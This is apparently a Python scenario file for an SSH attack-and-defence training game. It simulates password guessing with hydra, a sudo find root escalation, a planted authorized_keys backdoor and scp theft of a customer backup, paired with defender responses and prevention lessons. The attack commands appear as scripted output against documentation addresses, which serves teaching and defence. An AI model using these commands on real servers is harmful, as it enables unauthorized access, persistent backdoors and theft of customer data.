"""SSH password guessing: weak login, unsafe sudo rule, planted key, stolen file.

Addresses come from ranges reserved for documentation, so they belong to nobody.
"""

from __future__ import annotations

import random

from ..engine.scenario import (
    Command,
    Move,
    Result,
    Scenario,
    Stage,
    Technique,
    Vulnerability,
)
from ..engine.world import (
    SSH,
    Account,
    AttackerMachine,
    DefenderMachine,
    FirewallRule,
    Session,
    Side,
    SshWorld,
)
from .common import decoy, join, pick_addresses, stamp

TARGET = "198.51.100.20"
OFFICE = "203.0.113.0/24"
USER = "deploy"
SECRET = "/srv/backups/customers.sql"
FILE_SIZE = "6.4GB"
KEY_LABEL = "attacker@kali"
# Where the attacker's SSH client keeps its open connection, so that scp can share it.
SOCKET = "~/.ssh/web01.sock"
FAKE_KEY = f"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISIMULATED {KEY_LABEL}"
HARDENING = "/etc/ssh/sshd_config.d/00-hardening.conf"

SCAN = Technique("T1595", "Active Scanning", "Reconnaissance")
GUESS = Technique("T1110.001", "Password Guessing", "Credential Access")
VALID_ACCOUNT = Technique("T1078.003", "Local Accounts", "Initial Access")
SUDO = Technique("T1548.003", "Sudo and Sudo Caching", "Privilege Escalation")
SSH_KEYS = Technique("T1098.004", "SSH Authorized Keys", "Persistence")
PROXY = Technique("T1090", "Proxy", "Command and Control")
LOCAL_DATA = Technique("T1005", "Data from Local System", "Collection")


# Facts about the true state


def _account(w: SshWorld) -> Account:
    return w.defender.accounts[USER]


def _password_works(w: SshWorld) -> bool:
    return w.defender.password_logins and not _account(w).locked


def _some_address_gets_in(w: SshWorld) -> bool:
    remaining = [w.attacker.address, *w.attacker.spare_addresses]
    return any(w.defender.reachable(a) for a in remaining)


def _backdoor_works(w: SshWorld) -> bool:
    return w.defender.root_key_logins and KEY_LABEL in w.defender.root_keys


def _no_answer(w: SshWorld) -> bool:
    return not w.defender.reachable(w.attacker.address)


def _no_session(w: SshWorld) -> bool:
    return w.attacker_session is None


def _key_copy_ended(w: SshWorld) -> bool:
    """A connection that is already open outlasts new firewall rules and settings, but not a ban or a deleted key."""
    if w.connected:
        return w.attacker.address in w.defender.banned or KEY_LABEL not in w.defender.root_keys
    return _no_answer(w) or not _backdoor_works(w)


def attacker_has_way_in(w: SshWorld) -> bool:
    if w.attacker_session:
        return True
    if not _some_address_gets_in(w):
        return False
    guessable = _password_works(w) and _account(w).weak_password
    return guessable or _backdoor_works(w)


# Attacker


def _closed(text: str, prompt: str = "$") -> Result:
    """What a command shows when the defender has closed the session it ran in."""
    out = f"Connection to {TARGET} closed by remote host."
    return Result(False, [Command(text, out, prompt)], "The attacker's session was closed.")


def _port(rng: random.Random) -> int:
    return rng.randrange(40000, 60000)


def _blocked(w: SshWorld, tool: str) -> str | None:
    """The error an SSH-based tool prints when it cannot connect, or None."""
    address = w.attacker.address
    if not _no_answer(w):
        return None
    w.attacker_knows.unreachable.add(address)
    why = "Connection refused" if address in w.defender.banned else "Connection timed out"
    if tool == "hydra":
        return f"[ERROR] could not connect to ssh://{TARGET}:22 - {why}"
    return f"ssh: connect to host {TARGET} port 22: {why}"


def _scan(w: SshWorld, rng: random.Random) -> Result:
    lines = [f"Nmap scan report for {TARGET}", "PORT   STATE    SERVICE VERSION"]
    for port in (22, 80):
        service, version = w.defender.services[port]
        if w.defender.reachable(w.attacker.address, port):
            lines.append(f"{port}/tcp open     {service:<7} {version}")
        else:
            lines.append(f"{port}/tcp filtered {service}")
    found = w.defender.reachable(w.attacker.address)
    w.attacker_knows.ssh_found = found
    if found:
        w.log("ssh", f"Connection closed by {w.attacker.address} port {_port(rng)}")
        summary = "Port 22 is open, so the server accepts SSH connections from anywhere."
    else:
        w.attacker_knows.unreachable.add(w.attacker.address)
        summary = "The firewall hides port 22 from this address."
    return Result(found, [Command(f"nmap -sV -p 22,80 {TARGET}", "\n".join(lines))], summary)


def _first_guesses(w: SshWorld) -> None:
    for port in (50110, 50112):
        w.log("ssh", f"Failed password for {USER} from {w.attacker.address} port {port} ssh2")


def _guess(w: SshWorld, rng: random.Random) -> Result:
    resuming = w.attacker.guesses_done > 0
    text = "hydra -R" if resuming else f"hydra -l {USER} -P wordlist.txt -t 4 ssh://{TARGET}"
    if error := _blocked(w, "hydra"):
        return Result(False, [Command(text, error)], "The server no longer answers this address.")
    if not w.defender.password_logins:
        w.attacker_knows.passwords_refused = True
        error = f"[ERROR] target ssh://{TARGET}:22/ does not support password authentication."
        return Result(False, [Command(text, error)], "The server no longer accepts passwords.")

    for _ in range(4):
        w.log(
            "ssh",
            f"Failed password for {USER} from {w.attacker.address} port {_port(rng)} ssh2",
        )
    w.attacker.guesses_done += 1
    account = _account(w)
    if account.locked or not account.weak_password:
        w.attacker_knows.passwords_refused = True
        out = "[STATUS] attack finished\n0 of 1 target completed, 0 valid password found"
        return Result(False, [Command(text, out)], "No password in the word list worked.")
    if w.attacker.guesses_done < w.attacker.guesses_needed:
        out = f"[DATA] attacking ssh://{TARGET}:22/\n[STATUS] 74.00 tries/min, still guessing"
        return Result(True, [Command(text, out)], "Guessing has started. No password found yet.")
    w.attacker_knows.password = account.password
    out = (
        f"[22][ssh] host: {TARGET}   login: {USER}   password: {account.password}\n"
        "1 of 1 target successfully completed, 1 valid password found"
    )
    return Result(
        True, [Command(text, out)], f"The password for {USER} was in the attacker's word list."
    )


def _login(w: SshWorld, rng: random.Random) -> Result:
    text = f"ssh {USER}@{TARGET}"
    if error := _blocked(w, "ssh"):
        return Result(False, [Command(text, error)], "The server no longer answers this address.")
    if not w.defender.password_logins:
        w.attacker_knows.passwords_refused = True
        error = f"{USER}@{TARGET}: Permission denied (publickey)."
        return Result(
            False, [Command(text, error)], "The stolen password is useless: SSH now needs a key."
        )
    source = f"{USER} from {w.attacker.address} port {_port(rng)} ssh2"
    if _account(w).locked or w.attacker_knows.password != _account(w).password:
        w.attacker_knows.passwords_refused = True
        w.attacker_knows.password = None
        w.log("ssh", f"Failed password for {source}")
        out = f"{USER}@{TARGET}'s password:\nPermission denied, please try again."
        return Result(False, [Command(text, out)], "The stolen password no longer works.")
    w.log("ssh", f"Accepted password for {source}")
    _open_session(w, USER)
    out = f"{USER}@{TARGET}'s password:\nWelcome to Ubuntu 24.04 LTS\n{USER}@web01:~$"
    return Result(True, [Command(text, out)], f"The attacker is logged in as {USER}.")


def _open_session(w: SshWorld, login: str) -> None:
    used = {s.terminal for s in w.defender.sessions}
    terminal = next(f"pts/{n}" for n in range(1, 50) if f"pts/{n}" not in used)
    w.defender.sessions.append(Session(login, w.attacker.address, terminal, login))


def _look_for_sudo(w: SshWorld, rng: random.Random) -> Result:
    programs = _account(w).sudo_without_password
    prompt = f"{USER}@web01:~$"
    if _no_session(w):
        return _closed("sudo -n -l", prompt)
    if not programs:
        out = "sudo: a password is required"
        return Result(
            False, [Command("sudo -n -l", out, prompt)], "No unsafe administrator rule is left."
        )
    w.attacker_knows.sudo_rule = True
    out = f"User {USER} may run the following commands on web01:\n" + "\n".join(
        f"    (root) NOPASSWD: {p}" for p in programs
    )
    return Result(
        True,
        [Command("sudo -n -l", out, prompt)],
        f"{USER} may run find as root without a password. That is enough to take over.",
    )


def _escalate(w: SshWorld, rng: random.Random) -> Result:
    text = r"sudo -n find . -exec /bin/sh \; -quit"
    prompt = f"{USER}@web01:~$"
    session = w.attacker_session
    if session is None:
        return _closed(text, prompt)
    if not _account(w).sudo_without_password:
        w.attacker_knows.sudo_rule = False
        out = "sudo: a password is required"
        return Result(False, [Command(text, out, prompt)], "The unsafe rule has been removed.")
    session.acting_as = "root"
    w.log(
        "sudo",
        f"{USER} : TTY={session.terminal} ; PWD=/home/{USER} ; USER=root ; "
        "COMMAND=/usr/bin/find . -exec /bin/sh ; -quit",
    )
    return Result(
        True,
        [Command(text, "#", prompt), Command("whoami", "root", "#")],
        "find started a shell with root's powers. The attacker now controls the machine.",
    )


def _plant_key(w: SshWorld, rng: random.Random) -> Result:
    text = f'echo "{FAKE_KEY}" >> /root/.ssh/authorized_keys'
    if _no_session(w):
        return _closed(text, "#")
    w.defender.root_keys.append(KEY_LABEL)
    w.attacker_knows.backdoor_planted = True
    return Result(
        True,
        [Command(text, "", "#")],
        "The attacker's key now opens the root account, whatever happens to passwords.",
    )


def _use_backdoor(w: SshWorld, rng: random.Random) -> Result:
    text = f"ssh -i backdoor root@{TARGET}"
    if error := _blocked(w, "ssh"):
        return Result(False, [Command(text, error)], "The server no longer answers this address.")
    if not _backdoor_works(w):
        w.attacker_knows.backdoor_refused = True
        error = f"root@{TARGET}: Permission denied (publickey)."
        return Result(False, [Command(text, error)], "The planted key no longer works.")
    w.log(
        "ssh",
        f"Accepted publickey for root from {w.attacker.address} port {_port(rng)} ssh2: "
        "ED25519 SHA256:SIMULATED",
    )
    _open_session(w, "root")
    out = "Welcome to Ubuntu 24.04 LTS\nroot@web01:~#"
    return Result(True, [Command(text, out)], "The attacker is back in, this time as root.")


def _open_key_copy(w: SshWorld) -> None:
    w.connected = True
    w.log("ssh", f"Accepted publickey for root from {w.attacker.address} port 51644 ssh2: ED25519 SHA256:SIMULATED")


def _steal(w: SshWorld, rng: random.Random) -> Result:
    text = f"scp -i backdoor root@{TARGET}:{SECRET} ."
    if _key_copy_ended(w):
        if error := _blocked(w, "ssh"):
            return Result(False, [Command(text, error)], "The server no longer answers this address.")
        w.attacker_knows.backdoor_refused = True
        error = f"root@{TARGET}: Permission denied (publickey)."
        return Result(False, [Command(text, error)], "The planted key no longer works.")
    return _copy_file(w, [], text)


def _steal_in_session(w: SshWorld, rng: random.Random) -> Result:
    """Copy the file over the connection that is already open, so blocks on new ones do not matter."""
    session = w.attacker_session
    if session is None:
        return _closed(f"scp -o ControlPath={SOCKET} {USER}@{TARGET}:/tmp/c.sql .")
    if session.login == "root":
        return _copy_file(w, [], f"scp -o ControlPath={SOCKET} root@{TARGET}:{SECRET} .")
    stage = f"install -m 644 {SECRET} /tmp/c.sql"
    if w.defender.secret_encrypted:
        w.attacker_knows.file_unreadable = True
        out = f"install: cannot stat '{SECRET}': No such file or directory"
        return Result(
            False,
            [Command(stage, out, "#")],
            "Only an encrypted copy of the customer file is left.",
        )
    return _copy_file(w, [Command(stage, "", "#")], f"scp -o ControlPath={SOCKET} {USER}@{TARGET}:/tmp/c.sql .")


def _copy_file(w: SshWorld, before: list[Command], text: str) -> Result:
    if w.defender.secret_encrypted:
        w.attacker_knows.file_unreadable = True
        out = f"scp: {SECRET}: No such file or directory"
        return Result(
            False,
            [*before, Command(text, out)],
            "Only an encrypted copy of the customer file is left.",
        )
    w.attacker.stolen = True
    out = f"customers.sql                       100%  {FILE_SIZE}"
    return Result(
        True, [*before, Command(text, out)], "The customer file is now on the attacker's machine."
    )


def _copied_part(w: SshWorld, share: float) -> tuple[str, str]:
    a = w.attacker
    # Never all of it, because then the copy would have finished.
    a.copied = min(0.99, a.copied + share * (1 - a.copied))
    printed = f"customers.sql                       {a.copied:4.0%}  {FILE_SIZE}   stalled"
    return printed, f"The attacker had {a.copied:.0%} of the customer file when the copy was cut off."


def _left_to_copy(w: SshWorld) -> float:
    return 1 - w.attacker.copied


def _change_address(w: SshWorld, rng: random.Random) -> Result:
    w.attacker.current += 1
    link = f"exit-{w.attacker.current}"
    out = f"[#] ip link add {link} type wireguard\n[#] ip link set mtu 1420 up dev {link}"
    return Result(
        True,
        [
            Command(f"sudo wg-quick up {link}", out),
            Command("curl -s ifconfig.me", w.attacker.address),
        ],
        f"The attacker now connects from {w.attacker.address}.",
    )


def _can_try_passwords(w: SshWorld) -> bool:
    k = w.attacker_knows
    return k.ssh_found and not k.passwords_refused and w.attacker.address not in k.unreachable


def _can_try_backdoor(w: SshWorld) -> bool:
    k = w.attacker_knows
    return k.backdoor_planted and not k.backdoor_refused and w.attacker.address not in k.unreachable


def _is_root(w: SshWorld) -> bool:
    s = w.attacker_session
    return s is not None and s.acting_as == "root"


def _can_change_address(w: SshWorld) -> bool:
    k = w.attacker_knows
    has_reason = not k.passwords_refused or (k.backdoor_planted and not k.backdoor_refused)
    return w.attacker.address in k.unreachable and bool(w.attacker.spare_addresses) and has_reason


ATTACKER_MOVES = (
    Move(
        id="scan",
        typed=(f"nmap {TARGET}",),
        side="attacker",
        title="Scan for open services",
        seconds=60,
        stage="scan",
        technique=SCAN,
        vulnerabilities=("open_ssh",),
        available=lambda w: (
            not w.attacker_knows.ssh_found
            and w.attacker.address not in w.attacker_knows.unreachable
        ),
        run=_scan,
        weight=lambda w: 10,
        why="I need to know what this server offers before I can attack it.",
        next_step="If SSH is open, try to guess a password.",
        guide="Shows which services answer this address. It needs no login and leaves one line in the server's log.",
        lesson=(
            "A scan knocks on the server's network ports to see which ones answer. "
            "An open SSH port tells the attacker there is a login to go after."
        ),
        prevention="Let only trusted networks reach SSH, so a stranger's scan finds nothing.",
    ),
    Move(
        id="guess_password",
        typed=(f"hydra {USER} *{TARGET}*", "hydra -R", f"medusa {USER} {TARGET}", f"ncrack {USER} *{TARGET}*"),
        side="attacker",
        alert="The login service counted an unusual number of failed logins.",
        title="Guess the password",
        seconds=420,
        stage="guess",
        technique=GUESS,
        vulnerabilities=("weak_password",),
        available=lambda w: (
            _can_try_passwords(w)
            and w.attacker_knows.password is None
            and w.attacker_session is None
        ),
        run=_guess,
        begins=_first_guesses,
        stops=lambda w: _no_answer(w) or not w.defender.password_logins,
        weight=lambda w: 9,
        why=f"SSH accepts passwords, and {USER} is a common account name.",
        next_step="Log in as soon as a password works.",
        guide=(
            "Tries common passwords over SSH, which can take several rounds. Each round leaves failed logins in the "
            "log. It fails if the server takes only keys, the account is locked or the password is not a common one."
        ),
        lesson=(
            "The tool tries common passwords one after another. "
            "It works because the password is common and nothing limits the attempts."
        ),
        prevention="Use SSH keys instead of passwords, and block addresses that keep failing.",
    ),
    Move(
        id="log_in",
        typed=(f"ssh {USER}@{TARGET}", f"ssh -l {USER} {TARGET}"),
        side="attacker",
        title="Log in with the stolen password",
        seconds=30,
        stage="login",
        technique=VALID_ACCOUNT,
        vulnerabilities=("password_only",),
        available=lambda w: (
            _can_try_passwords(w)
            and w.attacker_knows.password is not None
            and w.attacker_session is None
        ),
        run=_login,
        stops=lambda w: _no_answer(w) or not _password_works(w),
        weight=lambda w: 9,
        why="I have a working password. I should use it before anyone changes it.",
        next_step="Look for a way to become administrator.",
        guide=(
            "Opens a session with the password that was found, as long as the server still accepts it. It looks like a "
            "normal login, but the log shows the address."
        ),
        lesson=(
            "To the server this looks like a normal login, because the password is right. "
            "That makes it harder to spot than the guessing."
        ),
        prevention="Ask for something besides a password, such as a key or a second factor.",
    ),
    Move(
        id="look_for_sudo",
        typed=("sudo -l|-nl|-ln|--list",),
        side="attacker",
        title="Look for administrator shortcuts",
        seconds=90,
        technique=SUDO,
        available=lambda w: (
            w.attacker_session is not None
            and w.attacker_session.login == USER
            and not _is_root(w)
            and not w.attacker_knows.sudo_rule
        ),
        run=_look_for_sudo,
        stops=_no_session,
        weight=lambda w: 9,
        why=f"{USER} is an ordinary account. I need to see what it may run as root.",
        next_step="Use any unsafe rule to become root.",
        guide=(
            "Lists what this account may run as administrator. It changes nothing, and any unsafe rule it finds is a "
            "way to become root."
        ),
        lesson=(
            "sudo lets chosen users run chosen programs as administrator. "
            "Listing those rules shows the attacker whether one of them can be abused."
        ),
        prevention="Review sudo rules often and remove any that skip the password.",
    ),
    Move(
        id="become_root",
        typed=("find -exec|-execdir *sh",),
        side="attacker",
        title="Become administrator",
        seconds=120,
        stage="admin",
        technique=SUDO,
        vulnerabilities=("sudo_rule",),
        available=lambda w: (
            w.attacker_session is not None
            and w.attacker_session.login == USER
            and not _is_root(w)
            and w.attacker_knows.sudo_rule
        ),
        run=_escalate,
        stops=_no_session,
        weight=lambda w: 10,
        why="find can start other programs, so running it as root gives me a root shell.",
        next_step="Plant a key so I can come back even if the password changes.",
        guide=(
            "Uses the rule for find to open a root shell, which can read every file. It leaves a line in the "
            "administrator log and fails if the rule has been removed."
        ),
        lesson=(
            "find can run another program for every file it finds. "
            "Started as root, it can open a shell that also has root's powers."
        ),
        prevention="Never give password-free sudo to a program that can start other programs.",
    ),
    Move(
        id="plant_key",
        typed=("echo|printf|cat|tee *root/.ssh/authorized_keys",),
        side="attacker",
        title="Plant a backdoor key",
        seconds=60,
        stage="backdoor",
        technique=SSH_KEYS,
        vulnerabilities=("root_keys",),
        available=lambda w: _is_root(w) and not w.attacker_knows.backdoor_planted,
        run=_plant_key,
        stops=_no_session,
        weight=lambda w: 8,
        why="If I am thrown out, my own key will let me straight back in as root.",
        next_step="Copy the customer file.",
        guide=(
            "Adds a key that opens the root account. It survives a new password or a locked account, but not the key "
            "being deleted or root logins being turned off. The customer file can then be copied with the key alone."
        ),
        lesson=(
            "SSH lets in anyone whose key is listed in the account's authorized_keys file. "
            "Adding a key there is a quiet way back in that survives a password change."
        ),
        prevention="Turn off root logins over SSH, and get an alert when authorized_keys changes.",
    ),
    Move(
        id="use_backdoor",
        typed=(f"ssh -i root@{TARGET}",),
        side="attacker",
        title="Return through the backdoor",
        seconds=30,
        technique=SSH_KEYS,
        available=lambda w: _can_try_backdoor(w) and w.attacker_session is None,
        run=_use_backdoor,
        stops=lambda w: _no_answer(w) or not _backdoor_works(w),
        weight=lambda w: 3,
        why="They closed my session, but my key may still be there.",
        next_step="Copy the customer file before they find the key.",
        guide=(
            "Logs in as root with the planted key, if the key still works and this address is not blocked. Copying the "
            "file with the key does not need this step."
        ),
        lesson=(
            "Closing the attacker's session was not enough. "
            "The planted key still opens the root account."
        ),
        prevention="After any break-in, check every way back in before calling it finished.",
    ),
    Move(
        id="steal_with_key",
        typed=(f"scp|rsync|sftp *root@{TARGET}:*customers*",),
        side="attacker",
        title="Copy the customer file",
        seconds=420,
        stage="steal",
        technique=LOCAL_DATA,
        vulnerabilities=("plain_backup",),
        available=lambda w: _can_try_backdoor(w) and not w.attacker_knows.file_unreadable,
        run=_steal,
        begins=_open_key_copy,
        stops=lambda w: _key_copy_ended(w) or w.defender.secret_encrypted,
        part=_copied_part,
        size=_left_to_copy,
        weight=lambda w: 8,
        why="My key gives me root over SSH, which is all scp needs to copy the file.",
        next_step="Leave with the file.",
        guide=(
            "Copies the file in one step with the planted key, even without an open session. It fails if the key no "
            "longer works or this address is blocked, and gains nothing if the file has been encrypted. What was copied "
            "before a cut-off is kept."
        ),
        lesson=(
            "scp copies files over SSH. With a root key, the attacker can read "
            "and take any file on the server."
        ),
        prevention="Encrypt backups and keep them on a different machine.",
    ),
    Move(
        id="steal_in_session",
        typed=(f"scp|rsync|sftp *{USER}@{TARGET}:*", f"scp|rsync|sftp -o *@{TARGET}:*", "install|cp *customers.sql"),
        side="attacker",
        title="Copy the file through the open session",
        seconds=420,
        stage="steal",
        technique=LOCAL_DATA,
        vulnerabilities=("plain_backup",),
        available=lambda w: _is_root(w) and not w.attacker_knows.file_unreadable,
        run=_steal_in_session,
        stops=lambda w: _no_session(w) or w.defender.secret_encrypted,
        part=_copied_part,
        size=_left_to_copy,
        weight=lambda w: 10,
        why="I am root in a session that is still open. The file can leave through that same connection.",
        next_step="Leave with the file.",
        guide=(
            "As root, copies the file over the connection that is already open. It needs no planted key, and it still "
            "works when this address is blocked at the firewall or passwords are turned off. It gains nothing if the "
            "file has been encrypted. It is cut off when the session is closed, but what was copied by then is kept."
        ),
        lesson=(
            "scp can share an SSH connection that is already open. No new login takes place, "
            "so rules that only stop new connections do not get in the way."
        ),
        prevention="Close the attacker's open sessions as well as their way in, and encrypt backups.",
    ),
    Move(
        id="change_address",
        typed=("wg-quick up",),
        side="attacker",
        title="Come back from another address",
        seconds=120,
        technique=PROXY,
        available=_can_change_address,
        run=_change_address,
        weight=lambda w: 7,
        why="They blocked my address, so I will connect through a different one.",
        next_step="Carry on from where I was stopped.",
        guide=(
            "Gets past a block on one address by connecting from another. It does not help if the server refuses every "
            "outside address, and each spare address can be used once."
        ),
        lesson=(
            "Blocking one address stops only that address. "
            "Attackers often have several and simply switch."
        ),
        prevention="Fix the weakness itself instead of only blocking addresses.",
    ),
)


# Defender

ADMIN = "admin@web01:~$"


def _cmd(text: str, output: str = "") -> Command:
    return Command(text, output, ADMIN)


def _read_ssh_log(w: SshWorld, rng: random.Random) -> Result:
    k = w.defender_knows
    lines = [entry for entry in w.defender.logs if entry.unit == "ssh"]
    new = lines[k.logs_read_to :]
    k.logs_read_to = len(lines)
    failed: set[str] = set()
    accepted: set[str] = set()
    for entry in new:
        address = entry.text.partition(" from ")[2].split(" ")[0]
        if entry.text.startswith("Failed"):
            failed.add(address)
        elif entry.text.startswith("Accepted"):
            accepted.add(address)
        else:
            k.probe_seen = True
    k.failed_logins_from |= failed
    k.accepted_logins_from |= accepted
    if accepted:
        summary = f"Someone logged in from {join(accepted)}, an address nobody here uses."
    elif failed:
        summary = f"Repeated failed logins for {USER} from {join(failed)}. This is an attack."
    elif new:
        summary = "One stranger connected and left. Suspicious, but not proof of an attack."
    else:
        summary = "Nothing new in the login log."
    text = "\n".join(f"{stamp(e.clock)} web01 sshd: {e.text}" for e in new[-8:])
    return Result(
        bool(new), [_cmd("sudo journalctl -u ssh -n 20", text or "-- No new entries --")], summary
    )


def _list_sessions(w: SshWorld, rng: random.Random) -> Result:
    rows = ["admin    pts/0   (203.0.113.8)"]
    rows += [f"{s.login:<8} {s.terminal}   ({s.source})" for s in w.defender.sessions]
    w.defender_knows.sessions = {s.login for s in w.defender.sessions}
    w.defender_knows.accepted_logins_from |= {s.source for s in w.defender.sessions}
    found = bool(w.defender.sessions)
    names = join({s.login for s in w.defender.sessions})
    summary = (
        f"An unknown visitor has an open session as {names}."
        if found
        else "Only the administrator is logged in."
    )
    return Result(found, [_cmd("who", "\n".join(rows))], summary)


def _read_sudo_log(w: SshWorld, rng: random.Random) -> Result:
    k = w.defender_knows
    lines = [entry for entry in w.defender.logs if entry.unit == "sudo"]
    new = lines[k.sudo_logs_read_to :]
    k.sudo_logs_read_to = len(lines)
    if new:
        k.root_shell_seen = True
    text = "\n".join(f"{stamp(e.clock)} web01 sudo: {e.text}" for e in new)
    summary = (
        f"{USER} used find to open a root shell. The attacker has full control."
        if new
        else "No new administrator commands."
    )
    return Result(
        bool(new),
        [_cmd("sudo journalctl _COMM=sudo -n 20", text or "-- No new entries --")],
        summary,
    )


def _check_keys(w: SshWorld, rng: random.Random) -> Result:
    found = KEY_LABEL in w.defender.root_keys
    w.defender_knows.backdoor_seen = w.defender_knows.backdoor_seen or found
    summary = (
        "There is a key here that nobody on the team added."
        if found
        else "No unknown keys can open the root account."
    )
    return Result(
        found,
        [_cmd("sudo cat /root/.ssh/authorized_keys", FAKE_KEY if found else "")],
        summary,
    )


def _unblocked(w: SshWorld) -> list[str]:
    k = w.defender_knows
    return sorted(k.hostile_addresses - k.blocked)


def _check_address(w: SshWorld, text: str) -> str | None:
    if any(address in text for address in _unblocked(w)):
        return None
    return "Name an address that you have seen attacking and not blocked yet."


def _ban(w: SshWorld, rng: random.Random) -> Result:
    addresses = _unblocked(w)
    w.defender.banned.update(addresses)
    w.defender_knows.blocked.update(addresses)
    cut = sum(w.defender.end_sessions(source=a) for a in addresses)
    summary = f"{join(set(addresses))} can no longer reach SSH."
    if cut:
        summary += " Its open session stopped responding too."
    text = f"sudo fail2ban-client set sshd banip {' '.join(addresses)}"
    return Result(True, [_cmd(text, str(len(addresses)))], summary)


def _firewall_block(w: SshWorld, rng: random.Random) -> Result:
    addresses = _unblocked(w)
    for address in addresses:
        w.defender.firewall.insert(0, FirewallRule("deny", address))
    w.defender_knows.blocked.update(addresses)
    return Result(
        True,
        [_cmd(f"sudo ufw prepend deny from {a}", "Rule inserted") for a in addresses],
        f"New connections from {join(set(addresses))} are dropped. Open sessions stay open.",
    )


def _keys_only(w: SshWorld, rng: random.Random) -> Result:
    w.defender.password_logins = False
    return Result(
        True,
        [
            _cmd(
                f'echo "PasswordAuthentication no" | sudo tee {HARDENING}',
                "PasswordAuthentication no",
            ),
            _cmd("sudo systemctl reload ssh"),
        ],
        "SSH now ignores passwords, so guessing and stolen passwords are useless.",
    )


def _office_only(w: SshWorld, rng: random.Random) -> Result:
    w.defender.firewall = [
        r
        for r in w.defender.firewall
        if not (r.action == "allow" and r.source == "any" and r.port == SSH)
    ]
    w.defender.firewall.append(FirewallRule("allow", OFFICE, SSH))
    return Result(
        True,
        [
            _cmd(f"sudo ufw allow from {OFFICE} to any port 22 proto tcp", "Rule added"),
            _cmd("sudo ufw delete allow 22/tcp", "Rule deleted"),
        ],
        "Only the office network can open new SSH connections. Open sessions stay open.",
    )


def _lock_account(w: SshWorld, rng: random.Random) -> Result:
    _account(w).locked = True
    closed = w.defender.end_sessions(login=USER)
    w.defender_knows.sessions.discard(USER)
    summary = f"{USER} is locked."
    summary += " The attacker's session was closed." if closed else " It had no open sessions."
    return Result(
        True,
        [
            _cmd(f"sudo passwd -l {USER}", "passwd: password changed."),
            _cmd(f"sudo loginctl terminate-user {USER}"),
        ],
        summary,
    )


def _remove_sudo_rule(w: SshWorld, rng: random.Random) -> Result:
    _account(w).sudo_without_password.clear()
    closed = w.defender.end_sessions(login=USER)
    w.defender_knows.sessions.discard(USER)
    summary = f"{USER} can no longer become root."
    if closed:
        summary += " The attacker's root shell was closed with the session."
    return Result(
        True,
        [
            _cmd(f"sudo rm /etc/sudoers.d/{USER}"),
            _cmd(f"sudo loginctl terminate-user {USER}"),
        ],
        summary,
    )


def _remove_key(w: SshWorld, rng: random.Random) -> Result:
    w.defender.root_keys.remove(KEY_LABEL)
    closed = w.defender.end_sessions(login="root")
    w.defender_knows.sessions.discard("root")
    summary = "The attacker's key no longer works."
    if closed:
        summary += " The session opened with it was closed."
    return Result(
        True,
        [
            _cmd(f"sudo sed -i '/{KEY_LABEL}/d' /root/.ssh/authorized_keys"),
            _cmd("sudo loginctl terminate-user root"),
        ],
        summary,
    )


def _no_root_login(w: SshWorld, rng: random.Random) -> Result:
    w.defender.root_key_logins = False
    return Result(
        True,
        [
            _cmd(f'echo "PermitRootLogin no" | sudo tee -a {HARDENING}', "PermitRootLogin no"),
            _cmd("sudo systemctl reload ssh"),
        ],
        "Nobody can log in to root over SSH, with any key. Open sessions stay open.",
    )


def _encrypt_backup(w: SshWorld, rng: random.Random) -> Result:
    w.defender.secret_encrypted = True
    return Result(
        True,
        [
            _cmd(f"sudo gpg --symmetric {SECRET}"),
            _cmd(f"sudo shred -u {SECRET}"),
        ],
        "Only an encrypted copy of the customer file is left on the server.",
    )


DEFENDER_MOVES = (
    Move(
        id="read_ssh_log",
        typed=(
            "journalctl -u ssh|sshd|ssh.service",
            "journalctl -ussh|-usshd|_COMM=sshd",
            "cat|less|more|tail|head|grep *auth.log",
            "lastb",
            "last",
        ),
        side="defender",
        title="Read the login log",
        seconds=90,
        available=lambda w: True,
        run=_read_ssh_log,
        weight=lambda w: 5 if not w.defender_knows.attack_seen else 2,
        why="The login log shows who has been trying to get in.",
        next_step="Block or lock out anyone who should not be there.",
        guide=(
            "Shows login attempts since the last look: failures, successes and their addresses. It does not show "
            "whether a session is still open."
        ),
        lesson=(
            "Every SSH attempt leaves a line in the log. Many failures from one address "
            "mean guessing. A success straight after them means it worked."
        ),
        prevention="Set up an alert for repeated failed logins so nobody has to notice by eye.",
    ),
    Move(
        id="list_sessions",
        typed=("who", "w", "loginctl list-sessions", "loginctl"),
        side="defender",
        title="See who is logged in",
        seconds=30,
        available=lambda w: True,
        run=_list_sessions,
        weight=lambda w: 4 if not w.defender_knows.attack_seen else 2,
        why="If the attacker is inside right now, I want to see the session.",
        next_step="Close any session that does not belong.",
        guide=(
            "Shows every session open right now, and where it comes from. Sessions stay open when passwords are turned "
            "off or an address is blocked at the firewall."
        ),
        lesson="who lists every open session, with the address each one came from.",
        prevention="Get an alert when an account logs in from an address it has never used.",
    ),
    Move(
        id="read_sudo_log",
        typed=("journalctl _COMM=sudo", "journalctl -t sudo", "journalctl *bin/sudo", "grep *sudo* *auth.log"),
        side="defender",
        title="Check administrator activity",
        seconds=90,
        available=lambda w: bool(w.defender_knows.accepted_logins_from),
        run=_read_sudo_log,
        weight=lambda w: 0 if w.defender_knows.root_shell_seen else 4,
        why="Someone got in. I need to know whether they became administrator.",
        next_step="If they did, look for anything they left behind.",
        guide=(
            "Shows what has been run as administrator, and so whether an intruder became root. Someone who had root "
            "may have left a key behind."
        ),
        lesson=(
            "sudo records each command it runs. A find command that starts a shell is a "
            "clear sign of someone turning a normal account into an administrator."
        ),
        prevention="Send administrator logs to another machine so an attacker cannot erase them.",
    ),
    Move(
        id="check_root_keys",
        typed=("cat|less|more|tail|head|grep|ls *root/.ssh*",),
        side="defender",
        title="Look for planted keys",
        seconds=45,
        available=lambda w: bool(w.defender_knows.accepted_logins_from),
        run=_check_keys,
        weight=lambda w: (
            0 if w.defender_knows.backdoor_seen else 6 if w.defender_knows.root_shell_seen else 2
        ),
        why="Attackers who reach root often leave a key so they can return.",
        next_step="Remove any key nobody recognizes.",
        guide="Lists the keys that open the root account. An unknown key is a way back in that no password change will close.",
        lesson=(
            "The authorized_keys file lists every key that can open the account. "
            "An unknown key there is a backdoor."
        ),
        prevention="Keep a list of approved keys and compare against it automatically.",
    ),
    Move(
        id="ban_address",
        check_typed=_check_address,
        typed=("fail2ban-client banip",),
        side="defender",
        title="Ban the attacking address",
        seconds=45,
        available=lambda w: bool(_unblocked(w)) and w.defender.open_to_everyone(),
        run=_ban,
        weight=lambda w: 3,
        why="This address is attacking us. Banning it is the fastest way to interrupt it.",
        next_step="Fix the weakness before they return from somewhere else.",
        guide=(
            "Stops all SSH traffic from the known attacking address, including a session it has open. It fixes no "
            "weakness, and the attacker may return from another address."
        ),
        lesson=(
